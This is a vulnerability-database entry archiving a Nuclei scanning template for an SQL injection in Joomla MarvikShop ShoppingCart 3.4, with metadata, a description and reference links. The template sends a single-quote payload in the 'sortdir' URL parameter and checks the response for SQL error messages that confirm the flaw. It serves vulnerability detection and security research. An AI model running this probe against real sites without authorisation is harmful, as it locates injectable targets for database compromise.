---
title: 'joomla-marvikshop-sqli: Joomla MarvikShop ShoppingCart 3.4 - Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla MarvikShop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-marvikshop-sqli.yaml
biupoc_url: https://poc.biu.life/ti/4VOz5Ji0xadtD8G6B760tjAoHVMLG-aGLvkG_gfUyPeyC7wc_r9yncgXU3O1lp7uwwBcDsVOiYHcvYc9E0A0BGntup6SgArKU-oMHe1ae4iE0q4Rwmektg
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_sqli/
- https://vulners.com/zdt/1337DAY-ID-38020
- https://www.marvikshop.com/en/forum-en/16-bug-report-and-feature-request-s/1976-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.html
- http://202.112.51.190:8080/vuln/VHN-429102
---

# joomla-marvikshop-sqli: Joomla MarvikShop ShoppingCart 3.4 - Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4VOz5Ji0xadtD8G6B760tjAoHVMLG-aGLvkG_gfUyPeyC7wc_r9yncgXU3O1lp7uwwBcDsVOiYHcvYc9E0A0BGntup6SgArKU-oMHe1ae4iE0q4Rwmektg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla MarvikShop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla MarvikShop ShoppingCart 3.4 is vulnerable to SQL injection which is a code injection technique that might destroy your database. SQL injection is one of the most common web hacking techniques. SQL injection is the placement of malicious code in SQL statements, via web page input.

## PoC

```yaml
id: joomla-marvikshop-sqli

info:
  name: Joomla MarvikShop ShoppingCart 3.4 - Sql Injection
  author: r3Y3r53
  severity: high
  description: |
    Joomla MarvikShop ShoppingCart 3.4 is vulnerable to SQL injection which is a code injection technique that might destroy your database. SQL injection is one of the most common web hacking techniques. SQL injection is the placement of malicious code in SQL statements, via web page input.
  reference:
    - https://vulners.com/zdt/1337DAY-ID-38020
    - https://cxsecurity.com/issue/WLB-2022100015
    - https://extensions.joomla.org/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: joomla,marvikshop,sqli,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?option=com_oscommerce&osMod=mshop_pl_src&manufacturers_id=7&sort=products_sort_order&page=index.php&format=xml&task=showproducts&view=med&sort=latest&sortdir=%27"

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "You have an error in your SQL syntax") && contains(body, "manufacturers_id") && contains(body, "products_price")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 490a0046304402201ebbb16a338d65eed0518aac8c05ee13ccee14c96787930d13ebcc7f1e7d721e022056a5981a5fdf80f6af2195e4cfb688dd6b3b152b241e99f991e48eb9426dd2a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-marvikshop-sqli-joomla-marvikshop-shoppingcart-3-4-sql-injection.yaml`](../../pocs/2025/2025_joomla-marvikshop-sqli-joomla-marvikshop-shoppingcart-3-4-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-marvikshop-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/joomla_marvikshop_sqli/
- https://vulners.com/zdt/1337DAY-ID-38020
- https://www.marvikshop.com/en/forum-en/16-bug-report-and-feature-request-s/1976-joomla-marvikshop-shoppingcart-3-4-cross-site-scripting.html
- http://202.112.51.190:8080/vuln/VHN-429102
